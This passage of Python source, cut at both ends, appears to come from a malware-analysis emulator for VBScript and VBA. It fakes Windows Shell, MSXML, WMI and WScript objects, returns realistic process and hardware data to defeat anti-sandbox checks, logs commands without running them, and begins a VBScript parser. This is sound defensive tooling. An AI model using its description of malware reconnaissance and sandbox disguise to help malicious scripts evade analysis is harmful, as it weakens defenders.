        ck = (self.path.lower(), len(data), hash(data[:4096]), hash(data[-4096:]))
        if ck not in cache:
            cache.clear()
            cache[ck] = self._unzip(data)
        return cache[ck]

    def _unzip(self, data: bytes) -> list[tuple[str, bytes]]:
        out: list[tuple[str, bytes]] = []
        total = 0
        with contextlib.suppress(zipfile.BadZipFile, OSError, ValueError, RuntimeError, NotImplementedError,
                                 EOFError):
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                for info in zf.infolist()[:_VB_UNZIP_MAX_FILES]:
                    room = LIMITS["max_layer_bytes"] - total
                    if info.is_dir() or info.flag_bits & 1 or room <= 0:
                        continue
                    if info.file_size > LIMITS["max_layer_bytes"]:
                        room = min(room, _VB_UNZIP_OVERSIZE_KEEP)
                    blob, size, digest = self._read_member(zf, info, room)
                    total += len(blob)
                    name = info.filename.replace("/", "\\")
                    if size > len(blob):
                        self.emu.log_obj(f"Shell.Folder zip member {name}: {size} bytes (sha256 {digest}), "
                                         f"captured first {len(blob)} bytes (size limit; padded payload?)")
                    out.append((name, blob))
        return out

    @staticmethod
    def _read_member(zf: zipfile.ZipFile, info: zipfile.ZipInfo, room: int) -> tuple[bytes, int, str]:
        """Stream a member: keep at most ``room`` bytes, but hash/count all of it (bounded at 1 GiB)."""
        keep = bytearray()
        h = hashlib.sha256()
        size = 0
        with zf.open(info) as fh:
            while size < (1 << 30):
                chunk = fh.read(1 << 20)
                if not chunk:
                    break
                h.update(chunk)
                size += len(chunk)
                if len(keep) < room:
                    keep += chunk[: room - len(keep)]
        return bytes(keep), size, h.hexdigest()

    def m_items(self) -> _VbShellItems:
        self.emu.log_obj(f"Shell.Folder.Items {self.path}")
        return _VbShellItems(self.emu, self)

    def m_self(self) -> _VbGeneric:
        g = _VbGeneric(self.emu, f"FolderItem {self.path}")
        g.props.update({"path": self.path, "name": self.props["title"]})
        return g

    def m_parsename(self, n: Any = None) -> _VbGeneric:
        g = _VbGeneric(self.emu, f"FolderItem {_vb_str(n)}")
        g.props.update({"path": self.path.rstrip("\\") + "\\" + _vb_str(n), "name": _vb_str(n)})
        return g

    def m_copyhere(self, src: Any = None, opts: Any = None) -> None:
        """Extract zip members (``Namespace(zip).Items()``) into this folder's path."""
        self.emu.log_obj(f"Shell.Folder.CopyHere -> {self.path}")
        if isinstance(src, _VbShellItems):
            for name, blob in src.folder.members():
                self.emu.fs_write(self.path.rstrip("\\") + "\\" + name, blob, False)
                self.emu.log_obj(f"Shell.Folder.CopyHere extracted {name} ({len(blob)} bytes) from {src.folder.path}")
        elif isinstance(src, _VbShellFolder):
            for name, blob in src.members():
                self.emu.fs_write(self.path.rstrip("\\") + "\\" + name, blob, False)
        elif isinstance(src, str):
            data = self.emu.fs_read(src)
            if data is not None:
                self.emu.fs_write(self.path.rstrip("\\") + "\\" + src.rsplit("\\", 1)[-1], data, False)

    def m_movehere(self, src: Any = None, opts: Any = None) -> None:
        self.m_copyhere(src, opts)


class _VbDomNode(_VbObj):
    progid = "IXMLDOMElement"

    def __init__(self, emu: "_VbInterp", tag: str) -> None:
        super().__init__(emu)
        self.props.update({"nodename": tag, "datatype": "", "text": ""})

    def m_nodetypedvalue(self) -> Any:
        dt = _vb_str(self.props.get("datatype")).lower()
        txt = _vb_str(self.props.get("text"))
        if dt == "bin.base64":
            try:
                clean = re.sub(r"[^A-Za-z0-9+/]", "", txt)
                return base64.b64decode(clean + "=" * (-len(clean) % 4))
            except (binascii.Error, ValueError) as exc:
                raise _VbError("bad base64") from exc
        if dt == "bin.hex":
            return bytes.fromhex(re.sub(r"[^0-9A-Fa-f]", "", txt)[: len(txt) // 2 * 2])
        return txt

    def s_nodetypedvalue(self, v: Any) -> None:
        dt = _vb_str(self.props.get("datatype")).lower()
        b = _vb_to_bytes(v)
        self.props["text"] = base64.b64encode(b).decode() if dt == "bin.base64" else (
            b.hex() if dt == "bin.hex" else _vb_str(v))

    def m_appendchild(self, c: Any = None) -> Any:
        return c


class _VbDom(_VbObj):
    progid = "MSXML2.DOMDocument"

    def m_createelement(self, tag: Any = None) -> _VbDomNode:
        return _VbDomNode(self.emu, _vb_str(tag))

    def m_loadxml(self, s: Any = None) -> bool:
        self.props["xml"] = _vb_str(s)
        self.emu.log_obj(f"DOMDocument.loadXML {_vb_str(s)[:200]}")
        return True

    def m_load(self, u: Any = None) -> bool:
        self.emu.add_url(_vb_str(u))
        return True

    def m_selectsinglenode(self, *a: Any) -> _VbDomNode:
        return _VbDomNode(self.emu, "node")

    def m_documentelement(self) -> _VbDomNode:
        return _VbDomNode(self.emu, "root")


class _VbWmiProcess(_VbObj):
    progid = "Win32_Process"

    def m_create(self, cmd: Any = None, *a: Any) -> int:
        self.emu.log_obj("Win32_Process.Create")
        self.emu.add_run(_vb_str(cmd))
        return 0


#: Realistic process list for WMI Win32_Process queries (anti-sandbox scripts
#: count processes and bail out on a near-empty machine).
_VB_WMI_PROCS = (
    "System Idle Process", "System", "Registry", "smss.exe", "csrss.exe", "wininit.exe", "csrss.exe",
    "winlogon.exe", "services.exe", "lsass.exe", "svchost.exe", "fontdrvhost.exe", "svchost.exe", "dwm.exe",
    "svchost.exe", "svchost.exe", "svchost.exe", "spoolsv.exe", "svchost.exe", "MsMpEng.exe", "svchost.exe",
    "SearchIndexer.exe", "sihost.exe", "svchost.exe", "taskhostw.exe", "explorer.exe", "ctfmon.exe",
    "StartMenuExperienceHost.exe", "RuntimeBroker.exe", "SearchApp.exe", "RuntimeBroker.exe",
    "SecurityHealthSystray.exe", "SecurityHealthService.exe", "OneDrive.exe", "msedge.exe", "msedge.exe",
    "msedge.exe", "OUTLOOK.EXE", "WINWORD.EXE", "Teams.exe", "conhost.exe", "audiodg.exe", "wscript.exe",
)
_VB_WMI_SYS32 = {"smss.exe", "csrss.exe", "wininit.exe", "winlogon.exe", "services.exe", "lsass.exe", "svchost.exe",
                 "fontdrvhost.exe", "dwm.exe", "spoolsv.exe", "sihost.exe", "taskhostw.exe", "ctfmon.exe",
                 "runtimebroker.exe", "securityhealthsystray.exe", "securityhealthservice.exe", "conhost.exe",
                 "audiodg.exe", "wscript.exe", "searchindexer.exe"}


def _vb_wmi_rows(cls: str, emu: "_VbInterp") -> list[dict[str, Any]]:
    """Plausible WMI instances for the common reconnaissance classes."""
    c = cls.lower()
    host, user = emu.env.get("COMPUTERNAME", "DESKTOP-NPA01"), emu.env.get("USERNAME", "user")
    if c in ("win32_process", "cim_process"):
        rows = []
        for i, n in enumerate(_VB_WMI_PROCS):
            pid = 0 if i == 0 else 4 if i == 1 else 400 + i * 148
            low = n.lower()
            if low in _VB_WMI_SYS32:
                path = "C:\\Windows\\System32\\" + n
            elif low == "explorer.exe":
                path = "C:\\Windows\\explorer.exe"
            elif low.endswith(".exe"):
                path = "C:\\Program Files\\" + n.rsplit(".", 1)[0] + "\\" + n
            else:
                path = ""
            cmd = (f'"{path}" ' + ("-k netsvcs -p" if low == "svchost.exe" else "")).strip() if path else ""
            if low == "wscript.exe":
                cmd = f'"{path}" "{EMU_SCRIPT_DIR}\\sample.vbs"'
            rows.append({"name": n, "caption": n, "processid": pid, "parentprocessid": 4 if pid else 0,
                         "executablepath": path, "commandline": cmd, "handle": str(pid),
                         "sessionid": 1 if i > 21 else 0, "threadcount": 4 + i % 13,
                         "workingsetsize": str(4_000_000 + i * 1_234_567)})
        return rows
    if c == "win32_computersystem":
        return [{"name": host, "caption": host, "manufacturer": "Dell Inc.", "model": "Latitude 7420",
                 "domain": "WORKGROUP", "username": f"{host}\\{user}", "numberofprocessors": 1,
                 "numberoflogicalprocessors": 8, "totalphysicalmemory": "17031761920", "partofdomain": False,
                 "systemtype": "x64-based PC", "hypervisorpresent": False}]
    if c == "win32_operatingsystem":
        return [{"caption": "Microsoft Windows 10 Pro", "name": "Microsoft Windows 10 Pro|C:\\Windows",
                 "version": "10.0.19045", "buildnumber": "19045", "osarchitecture": "64-bit",
                 "csname": host, "registereduser": user, "systemdirectory": "C:\\Windows\\system32",
                 "windowsdirectory": "C:\\Windows", "totalvisiblememorysize": "16632580",
                 "freephysicalmemory": "7340032", "oslanguage": 1033, "locale": "0409", "countrycode": "1",
                 "lastbootuptime": "20260101080000.500000+000", "installdate": "20240315101500.000000+000",
                 "numberofprocesses": len(_VB_WMI_PROCS), "producttype": 1}]
    if c == "win32_processor":
        return [{"name": "11th Gen Intel(R) Core(TM) i7-1185G7 @ 3.00GHz", "numberofcores": 4,
                 "numberoflogicalprocessors": 8, "manufacturer": "GenuineIntel", "maxclockspeed": 3000,
                 "processorid": "BFEBFBFF000806C1", "deviceid": "CPU0", "architecture": 9}]
    if c == "win32_bios":
        return [{"manufacturer": "Dell Inc.", "serialnumber": "7KQ2M43", "smbiosbiosversion": "1.21.0",
                 "version": "DELL   - 20170001", "name": "1.21.0", "releasedate": "20230612000000.000000+000"}]
    if c in ("win32_diskdrive",):
        return [{"model": "NVMe SAMSUNG MZVLB512HBJQ-000L7", "size": "512105932800", "caption":
                 "NVMe SAMSUNG MZVLB512HBJQ-000L7", "interfacetype": "SCSI", "serialnumber": "0025_3881_91B0_1C2E",
                 "deviceid": "\\\\.\\PHYSICALDRIVE0", "mediatype": "Fixed hard disk media"}]
    if c in ("win32_logicaldisk", "win32_volume"):
        return [{"deviceid": "C:", "name": "C:", "caption": "C:", "drivetype": 3, "filesystem": "NTFS",
                 "size": "510770802688", "freespace": "201863467008", "volumeserialnumber": "5A3C1E2F",
                 "volumename": "Windows"}]
    if c == "win32_computersystemproduct":
        return [{"name": "Latitude 7420", "vendor": "Dell Inc.", "identifyingnumber": "7KQ2M43",
                 "uuid": "4C4C4544-0051-3210-8037-B7C04F4D3433", "version": ""}]
    if c == "win32_videocontroller":
        return [{"name": "Intel(R) Iris(R) Xe Graphics", "caption": "Intel(R) Iris(R) Xe Graphics",
                 "adapterram": 1073741824, "videoprocessor": "Intel(R) Iris(R) Xe Graphics Family",
                 "currenthorizontalresolution": 1920, "currentverticalresolution": 1080}]
    if c == "win32_physicalmemory":
        return [{"capacity": "8589934592", "manufacturer": "Micron", "speed": 3200} for _ in range(2)]
    if c in ("win32_networkadapterconfiguration", "win32_networkadapter"):
        return [{"description": "Intel(R) Wi-Fi 6 AX201 160MHz", "macaddress": "F4:26:79:3A:5C:12",
                 "ipenabled": True, "ipaddress": _VbArray(items=["192.168.1.23", "fe80::1c2e:4b1a:9d3f:77a1"]),
                 "defaultipgateway": _VbArray(items=["192.168.1.1"]), "dhcpenabled": True,
                 "dnshostname": host, "name": "Intel(R) Wi-Fi 6 AX201 160MHz", "netenabled": True}]
    if c == "antivirusproduct":
        return [{"displayname": "Windows Defender", "productstate": 397568,
                 "pathtosignedproductexe": "windowsdefender://"}]
    if c in ("win32_useraccount",):
        return [{"name": user, "fullname": "", "domain": host, "disabled": False, "localaccount": True,
                 "sid": "S-1-5-21-3623811015-3361044348-30300820-1001"}]
    if c == "win32_service":
        return [{"name": n, "displayname": n, "state": "Running", "startmode": "Auto"}
                for n in ("WinDefend", "wuauserv", "Spooler", "Dhcp", "Dnscache", "EventLog", "LanmanWorkstation")]
    if c == "win32_startupcommand":
        return [{"name": "OneDrive", "command": '"C:\\Program Files\\OneDrive\\OneDrive.exe" /background',
                 "location": "HKU\\...\\Run", "user": user}]
    return []


_VB_WQL_FROM_RE = re.compile(r"(?is)\bfrom\s+(\w+)(?:\s+where\s+(.*))?$")
_VB_WQL_COND_RE = re.compile(r"(?i)(\w+)\s*(=|<>|!=|like)\s*(?:'([^']*)'|\"([^\"]*)\"|(\S+))")


def _vb_wql_match(row: dict, where: str) -> bool:
    """Tiny WQL WHERE evaluator: ``a = 'x' [and|or b like '%y%']`` (unknown -> match)."""
    results: list[bool] = []
    joins = re.findall(r"(?i)\s(and|or)\s", " " + where + " ")
    for m in _VB_WQL_COND_RE.finditer(where):
        key, op, val = m.group(1).lower(), m.group(2).lower(), next(g for g in m.group(3, 4, 5) if g is not None)
        if key not in row:
            results.append(True)
            continue
        cur = _vb_str(row[key]).lower()
        val = val.lower()
        if op == "like":
            rx = "^" + re.escape(val).replace("%", ".*").replace("_", ".") + "$"
            ok = re.match(rx, cur) is not None
        else:
            ok = cur == val
            ok = not ok if op in ("<>", "!=") else ok
        results.append(ok)
    if not results:
        return True
    out = results[0]
    for j, r in zip(joins, results[1:]):
        out = (out and r) if j.lower() == "and" else (out or r)
    return out


class _VbWmiObject(_VbObj):
    """One WMI instance (SWbemObject): properties + a few methods."""

    def __init__(self, emu: "_VbInterp", cls: str, row: dict[str, Any]) -> None:
        super().__init__(emu)
        self.progid = cls
        self.props.update(row)

    def m_terminate(self, *a: Any) -> int:
        self.emu.log_obj(f"{self.progid}.Terminate {_vb_str(self.props.get('name'))}")
        return 0

    def m_getowner(self, *a: Any) -> int:
        return 0

    def m_create(self, cmd: Any = None, *a: Any) -> int:
        self.emu.log_obj(f"{self.progid}.Create")
        self.emu.add_run(_vb_str(cmd))
        return 0

    def m_properties_(self) -> _VbCollection:
        return _VbCollection(self.emu, [_VbGeneric(self.emu, k) for k in self.props])


class _VbWmiSet(_VbCollection):
    progid = "SWbemObjectSet"

    def m_itemindex(self, i: Any = None) -> Any:
        i = _vb_int(i)
        if i < 0 or i >= len(self.items):
            raise _VbError("Subscript out of range")
        return self.items[i]


def _vb_wmi_query(emu: "_VbInterp", q: str) -> _VbWmiSet:
    m = _VB_WQL_FROM_RE.search(q.strip())
    cls = m.group(1) if m else q.strip()
    rows = _vb_wmi_rows(cls, emu)
    if m and m.group(2):
        rows = [r for r in rows if _vb_wql_match(r, m.group(2))]
    return _VbWmiSet(emu, [_VbWmiObject(emu, cls, r) for r in rows])


class _VbWmi(_VbObj):
    progid = "SWbemServices"

    def m_get(self, cls: Any = None) -> _VbObj:
        if re.search(r"(?i)win32_process(startup)?$", _vb_str(cls)):
            return _VbWmiProcess(self.emu)
        return _VbGeneric(self.emu, f"WMI {_vb_str(cls)}")

    def m_execquery(self, q: Any = None, *a: Any) -> _VbCollection:
        self.emu.log_obj(f"WMI.ExecQuery {_vb_str(q)}")
        return _vb_wmi_query(self.emu, _vb_str(q))

    def m_instancesof(self, c: Any = None, *a: Any) -> _VbCollection:
        self.emu.log_obj(f"WMI.InstancesOf {_vb_str(c)}")
        return _vb_wmi_query(self.emu, _vb_str(c))


class _VbLocator(_VbObj):
    progid = "WbemScripting.SWbemLocator"

    def m_connectserver(self, *a: Any) -> _VbWmi:
        return _VbWmi(self.emu)


class _VbArgs(_VbObj):
    progid = "WshArguments"
    default = "item"

    def m_item(self, i: Any = None) -> Any:
        raise _VbError("Subscript out of range")

    def m_count(self) -> int:
        return 0

    def m_length(self) -> int:
        return 0

    def m_named(self) -> _VbDict:
        return _VbDict(self.emu)

    def m_unnamed(self) -> _VbCollection:
        return _VbCollection(self.emu)


class _VbStdOut(_VbObj):
    progid = "StdOut"

    def m_write(self, s: Any = None) -> None:
        self.emu.output.append(_vb_str(s))

    def m_writeline(self, s: Any = None) -> None:
        self.emu.output.append(_vb_str(s))

    def m_close(self) -> None:
        return None


class _VbWScript(_VbObj):
    progid = "WScript"

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu)
        self.props.update({"scriptfullname": EMU_SCRIPT_DIR + "\\sample.vbs", "scriptname": "sample.vbs",
                           "path": "C:\\Windows\\System32", "fullname": "C:\\Windows\\System32\\wscript.exe",
                           "name": "Windows Script Host", "version": "5.812", "buildversion": 10240,
                           "interactive": True, "timeout": 0})

    def m_echo(self, *args: Any) -> None:
        self.emu.output.append(" ".join(_vb_str(a) for a in args))

    def m_sleep(self, ms: Any = None, *a: Any) -> None:
        self.emu.sleep_ms(ms)

    def m_quit(self, *a: Any) -> None:
        raise _VbQuit()

    def m_createobject(self, p: Any = None, *a: Any) -> _VbObj:
        return self.emu.create_object(_vb_str(p))

    def m_getobject(self, p: Any = None, *a: Any) -> _VbObj:
        return self.emu.get_object(_vb_str(p))

    def m_arguments(self, i: Any = None) -> Any:
        a = _VbArgs(self.emu)
        return a if i is None else a.m_item(i)

    def m_stdout(self) -> _VbStdOut:
        return _VbStdOut(self.emu)

    def m_stderr(self) -> _VbStdOut:
        return _VbStdOut(self.emu)

    def m_stdin(self) -> _VbTextStream:
        return _VbTextStream(self.emu, "StdIn", "r", "")

    def m_connectobject(self, *a: Any) -> None:
        return None

    def m_disconnectobject(self, *a: Any) -> None:
        return None


class _VbErr(_VbObj):
    progid = "Err"
    default = "number"

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu)
        self.props.update({"number": 0, "description": "", "source": ""})

    def m_clear(self) -> None:
        self.props.update({"number": 0, "description": ""})

    def m_raise(self, n: Any = None, src: Any = None, desc: Any = None, *a: Any) -> None:
        raise _VbError(f"Err.Raise {_vb_str(n)} {_vb_str(desc)}")


class _VbDebug(_VbObj):
    progid = "Debug"

    def m_print(self, *a: Any) -> None:
        self.emu.output.append(" ".join(_vb_str(x) for x in a))

    def m_assert(self, *a: Any) -> None:
        return None


class _VbApplication(_VbGeneric):
    """VBA Application: Run calls a macro by name; everything else is recorded."""

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu, "Application")

    def vb_call(self, name: str, args: list) -> Any:
        n = name.lower()
        if n == "run" and args:
            target = _vb_str(args[0]).split("!")[-1].split(".")[-1].lower()
            proc = self.emu.procs.get(target)
            if proc is not None:
                return self.emu.call_proc_values(proc, list(args[1:]))
        if n in ("wait", "ontime", "screenupdating", "displayalerts", "enableevents"):
            return True
        if n == "version":
            self.emu.env_reads.add("office")
            return self.emu.office_version
        if n in ("build", "calculationversion"):
            self.emu.env_reads.add("office")
            return {"16.0": 17928, "15.0": 5363, "14.0": 7268, "12.0": 6787}.get(self.emu.office_version, 17928)
        if n == "international" and args and _vb_int(args[0]) in (1, 2):  # xlCountryCode / xlCountrySetting
            self.emu.env_reads.add("lcid")
            return _VB_LCID_COUNTRY.get(self.emu.lcid, 1)
        return super().vb_call(name, args)


class _VbFuncRef(_VbObj):
    """``GetRef("name")``: a callable reference to a script Sub/Function."""

    def __init__(self, emu: "_VbInterp", name: str) -> None:
        super().__init__(emu)
        self.pname = _vb_name(name.strip())
        self.progid = f"GetRef({name.strip()[:100]})"

    def vb_default(self, args: list) -> Any:
        proc = self.emu.procs.get(self.pname)
        if proc is None:
            self.emu.log_obj(f"{self.progid}({', '.join(_vb_safe_repr(a) for a in args)})")
            return None
        return self.emu.call_proc_values(proc, list(args))

    def vb_value(self) -> Any:
        return self.vb_default([])


class _VbProc:
    """A user Sub/Function."""

    __slots__ = ("name", "params", "body", "is_func")

    def __init__(self, name: str, params: list[tuple], body: list, is_func: bool) -> None:
        self.name, self.params, self.body, self.is_func = name, params, body, is_func


# --- tokenizer -------------------------------------------------------------------

_VB_TOK_RE = re.compile(r"""
 (?P<ws>[ \t\f\v\u00a0\u3000]+)
|(?P<nl>\r\n|\r|\n)
|(?P<named>:=)
|(?P<colon>:+(?!=))
|(?P<comment>'[^\r\n]*)
|(?P<str>"[^"\r\n]*(?:""[^"\r\n]*)*")
|(?P<date>\#[0-9][0-9/\-:.\ APMapm]{0,30}\#)
|(?P<hex>&[Hh][0-9A-Fa-f]+&?)
|(?P<oct>&[Oo][0-7]+&?)
|(?P<num>(?:\d+\.\d*|\.\d+|\d+)(?:[eE][-+]?\d+)?[%!#@]?)
|(?P<id>[A-Za-z\u00c0-\uffff][A-Za-z0-9_\u00c0-\uffff]*\$?|\[[^\]\r\n]{1,200}\]|_[A-Za-z0-9_]+)
|(?P<op><>|<=|>=|=<|=>|><|[-+*/\\^&=<>(),.;\#!])
|(?P<bad>.)
""", re.X | re.S)


def _vb_preprocess(code: str) -> str:
    code = (code or "").lstrip("\ufeff").replace("\x00", "")
    code = re.sub(r"(?im)^[ \t]*#(?:if|else|elseif|end\s*if|const)\b[^\r\n]*", "", code)
    code = re.sub(r"(?:(?<=[ \t])|(?<=[&,(+=]))_[ \t]*(?:'[^\r\n]*)?\r?\n", " ", code)
    return code


def _vb_tokenize(code: str) -> list[tuple[str, str, int]]:
    """Tokenize VBScript into (type, value, line) triples."""
    code = _vb_preprocess(code)
    toks: list[tuple[str, str, int]] = []
    line = 1
    pos = 0
    n = len(code)
    while pos < n:
        m = _VB_TOK_RE.match(code, pos)
        if m is None:  # pragma: no cover - (?P<bad>.) always matches
            pos += 1
            continue
        kind = m.lastgroup or "bad"
        val = m.group(0)
        pos = m.end()
        if kind in ("ws", "comment", "bad"):
            continue
        if kind == "nl":
            if not toks or toks[-1][0] != "nl":
                toks.append(("nl", "\n", line))
            line += 1
            continue
        if kind == "colon":
            # runs of ':' / blank lines (padding) collapse into one separator token
            if not toks or toks[-1][0] != "nl":
                toks.append(("nl", ":", line))
            continue
        if kind == "named":
            toks.append(("op", ":=", line))
            continue
        if kind == "op" and val == "." and m.start() > 0 and code[m.start() - 1] in " \t(,":
            val = " ."  # with-member start, not a member access on the previous token
        if kind == "id" and val.lower() == "rem" and (not toks or toks[-1][0] == "nl"):
            j = code.find("\n", pos)
            pos = n if j < 0 else j
            continue
        toks.append((kind, val, line))
    toks.append(("eof", "", line))
    return toks


def _vb_name(v: str) -> str:
    if v.startswith("[") and v.endswith("]"):
        v = v[1:-1]
    return v.rstrip("$").lower()


# --- parser ----------------------------------------------------------------------

_VB_END_KW = {"if", "sub", "function", "select", "with", "property", "class", "type", "enum"}
_VB_HARD = {"end:sub", "end:function", "end:property", "end:class"}
_VB_BIN_LEVELS: list[Any] = [
    {"imp"}, {"eqv"}, {"xor"}, {"or"}, {"and"}, "NOT",
    {"=", "<>", "<", ">", "<=", ">=", "is", "like"}, {"&"}, {"+", "-"}, {"mod"}, {"\\"}, {"*", "/"},
    "NEG", "POW",
]
_VB_WORD_OPS = {"mod", "and", "or", "xor", "eqv", "imp", "is", "like"}


class _VbParser:
    """Recursive-descent VBScript parser producing tuple ASTs."""

    def __init__(self, toks: list[tuple[str, str, int]]) -> None:
        self.t = toks
        self.i = 0

    # -- token helpers
    def peek(self, k: int = 0) -> tuple[str, str, int]:
        j = self.i + k
        return self.t[j] if j < len(self.t) else ("eof", "", 0)

    def kw(self, k: int = 0) -> str | None:
        tp, v, _ = self.peek(k)
        return v.lower() if tp == "id" else None

    def op(self, k: int = 0) -> str | None:
        tp, v, _ = self.peek(k)
        return v if tp == "op" else None

    def adv(self) -> tuple[str, str, int]:
        tok = self.peek()
        self.i += 1
        return tok

    def eos(self) -> bool:
        return self.peek()[0] in ("nl", "eof")

    def skip_nl(self) -> None:
        while self.peek()[0] == "nl":
            self.i += 1

    def skip_line(self) -> None:
        while not (self.peek()[0] == "eof" or (self.peek()[0] == "nl" and self.peek()[1] == "\n")):
            self.i += 1

    def expect_op(self, o: str) -> None:
        if self.op() != o:
            raise _VbParseError(f"expected '{o}' got '{self.peek()[1]}'")
        self.i += 1

    def expect_kw(self, k: str) -> None:
        if self.kw() != k:
            raise _VbParseError(f"expected '{k}' got '{self.peek()[1]}'")
        self.i += 1

    def ident(self) -> str:
        tp, v, _ = self.peek()
        if tp != "id":
            raise _VbParseError(f"identifier expected, got '{v}'")
        self.i += 1
        return _vb_name(v)

    def dotted(self) -> str:
        parts = [self.ident()]
        while self.op() == "." and self.peek(1)[0] == "id":
            self.i += 1
            parts.append(self.ident())
        return ".".join(parts)

    def line_text(self, start: int) -> str:
        out = []
        j = start
        while j < len(self.t) and self.t[j][0] not in ("eof",) and not (self.t[j][0] == "nl" and self.t[j][1] == "\n"):
            out.append(self.t[j][1])
            j += 1
        return " ".join(out)[:200]

    def terminator(self) -> str | None:
        k = self.kw()
        if k == "end" and self.kw(1) in _VB_END_KW:
            return "end:" + str(self.kw(1))
        if k in ("else", "elseif", "next", "loop", "wend", "case"):
            return k
        return None

    # -- program / blocks
    def parse_program(self) -> list:
        out: list = []
        while self.peek()[0] != "eof":
            out.extend(self.parse_block(set()))
            if self.peek()[0] != "eof":
                start = self.i
                ln = self.peek()[2]
                self.skip_line()
                if self.i == start:
                    self.i += 1
                out.append(("skip", ln, "stray " + self.line_text(start)))
        return out

    def parse_block(self, stops: set[str]) -> list:
        out: list = []
        while True:
            self.skip_nl()
            if self.peek()[0] == "eof":
                return out
            term = self.terminator()
            if term:
                if term in stops or term in _VB_HARD or not stops and term in _VB_HARD:
                    return out
                if not stops:
                    return out
                start = self.i
                ln = self.peek()[2]
                self.skip_line()
                out.append(("skip", ln, "stray " + self.line_text(start)))
                continue
            st = self.parse_statement_safe()
            if st is not None:
                out.append(st)

    def parse_statement_safe(self) -> tuple | None:
        start = self.i
        ln = self.peek()[2]
        try:
            st = self.parse_statement()
            if not self.eos():
                raise _VbParseError(f"unexpected '{self.peek()[1]}'")
            return st
        except (_VbParseError, RecursionError, IndexError, ValueError) as exc:
            self.i = start
            text = self.line_text(start)
            self.skip_line()
            if self.i == start:
                self.i += 1
            return ("skip", ln, f"{text} ({exc})"[:300])

    def parse_inline(self, stop_else: bool) -> list:
        out: list = []
        while True:
            tp, v, _ = self.peek()
            if tp == "eof" or (tp == "nl" and v == "\n"):
                break
            if tp == "nl":
                self.i += 1
                continue
            if stop_else and self.kw() == "else":
                break
            out.append(self.parse_statement())
        return out

    # -- statements
    def parse_statement(self) -> tuple:
        k = self.kw()
        ln = self.peek()[2]
        if k is None:
            if self.op() in (".", " ."):
                return self.parse_exprstmt(ln)
            raise _VbParseError(f"unexpected '{self.peek()[1]}'")
        if k in ("public", "private", "static", "global", "friend"):
            nk = self.kw(1)
            self.adv()
            if nk == "default":
                self.adv()
                nk = self.kw()
            if nk in ("sub", "function", "property", "declare", "const", "type", "enum", "event", "class"):
                return self.parse_statement()
            return self.parse_dim(ln)
        if k == "dim":
            self.adv()
            return self.parse_dim(ln)
        fn = getattr(self, "st_" + k, None)
        if fn is not None:
            return fn(ln)
        return self.parse_exprstmt(ln)

    def parse_dim(self, ln: int) -> tuple:
        items = []
        if self.kw() == "withevents":
            self.adv()
        while True:
            name = self.ident()
            dims = None
            newcls = None
            if self.op() == "(":
                self.adv()
                dims = []
                while self.op() != ")":
                    e = self.parse_expr()
                    if self.kw() == "to":
                        self.adv()
                        e = self.parse_expr()
                    dims.append(e)
                    if self.op() == ",":
                        self.adv()
                        continue
                    break
                self.expect_op(")")
            if self.kw() == "as":
                self.adv()
                if self.kw() == "new":
                    self.adv()
                    newcls = self.dotted()
                else:
                    self.dotted()
                if self.op() == "*":
                    self.adv()
                    self.parse_operand()
            items.append((name, dims, newcls))
            if self.op() == ",":
                self.adv()
                continue
            break
        return ("dim", ln, items)

    def st_const(self, ln: int) -> tuple:
        self.adv()
        items = []
        while True:
            name = self.ident()
            if self.kw() == "as":
                self.adv()
                self.dotted()
            self.expect_op("=")
            items.append((name, self.parse_expr()))
            if self.op() == ",":
                self.adv()
                continue
            break
        return ("const", ln, items)

    def st_redim(self, ln: int) -> tuple:
        self.adv()
        preserve = False
        if self.kw() == "preserve":
            self.adv()
            preserve = True
        items = []
        while True:
            name = self.ident()
            self.expect_op("(")
            dims = []
            while self.op() != ")":
                e = self.parse_expr()
                if self.kw() == "to":
                    self.adv()
                    e = self.parse_expr()
                dims.append(e)
                if self.op() == ",":
                    self.adv()
                    continue
                break
            self.expect_op(")")
            if self.kw() == "as":
                self.adv()
                self.dotted()
            items.append((name, dims))
            if self.op() == ",":
                self.adv()
                continue
            break
        return ("redim", ln, preserve, items)

    def st_set(self, ln: int) -> tuple:
        self.adv()
        target, _, _ = self.parse_postfix()
        self.expect_op("=")
        return ("assign", ln, target, self.parse_expr())

    st_let = st_set

    def st_if(self, ln: int) -> tuple:
        self.adv()
        cond = self.parse_expr()
        self.expect_kw("then")
        if not self.eos():
            then_body = self.parse_inline(stop_else=True)
            else_body: list = []
            if self.kw() == "else":
                self.adv()
                else_body = self.parse_inline(stop_else=False)
            if self.kw() == "end" and self.kw(1) == "if":
                self.adv()
                self.adv()
            return ("if", ln, [(cond, then_body)], else_body)
        branches = [(cond, self.parse_block({"else", "elseif", "end:if"}))]
        else_body = []
        while True:
            t = self.terminator()
            if t == "elseif":
                self.adv()
                c = self.parse_expr()
                self.expect_kw("then")
                if not self.eos():
                    branches.append((c, self.parse_inline(stop_else=False)))
                else:
                    branches.append((c, self.parse_block({"else", "elseif", "end:if"})))
            elif t == "else":
                self.adv()
                else_body = self.parse_block({"end:if"})
            elif t == "end:if":
                self.adv()
                self.adv()
                break
            else:
                break
        return ("if", ln, branches, else_body)

    def _close_next(self) -> None:
        if self.kw() == "next":
            self.adv()
            while not self.eos():
                self.adv()

    def st_for(self, ln: int) -> tuple:
        self.adv()
        if self.kw() == "each":
            self.adv()
            var = self.ident()
            self.expect_kw("in")
            coll = self.parse_expr()
            body = self.parse_block({"next"})
            self._close_next()
            return ("foreach", ln, var, coll, body)
        var = self.ident()
        self.expect_op("=")
        start = self.parse_expr()
        self.expect_kw("to")
        end = self.parse_expr()
        step = None
        if self.kw() == "step":
            self.adv()
            step = self.parse_expr()
        body = self.parse_block({"next"})
        self._close_next()
        return ("for", ln, var, start, end, step, body)

    def st_do(self, ln: int) -> tuple:
        self.adv()
        pk = pc = qk = qc = None
        if self.kw() in ("while", "until"):
            pk = self.kw()
            self.adv()
            pc = self.parse_expr()
        body = self.parse_block({"loop"})
        if self.kw() == "loop":
            self.adv()
            if self.kw() in ("while", "until"):
                qk = self.kw()
                self.adv()
                qc = self.parse_expr()
        return ("do", ln, pk, pc, qk, qc, body)

    def st_while(self, ln: int) -> tuple:
        self.adv()
        cond = self.parse_expr()
        body = self.parse_block({"wend"})
        if self.kw() == "wend":
            self.adv()
        return ("do", ln, "while", cond, None, None, body)

    def st_select(self, ln: int) -> tuple:
        self.adv()
        self.expect_kw("case")
        subject = self.parse_expr()
        cases: list = []
        else_body: list | None = None
        while True:
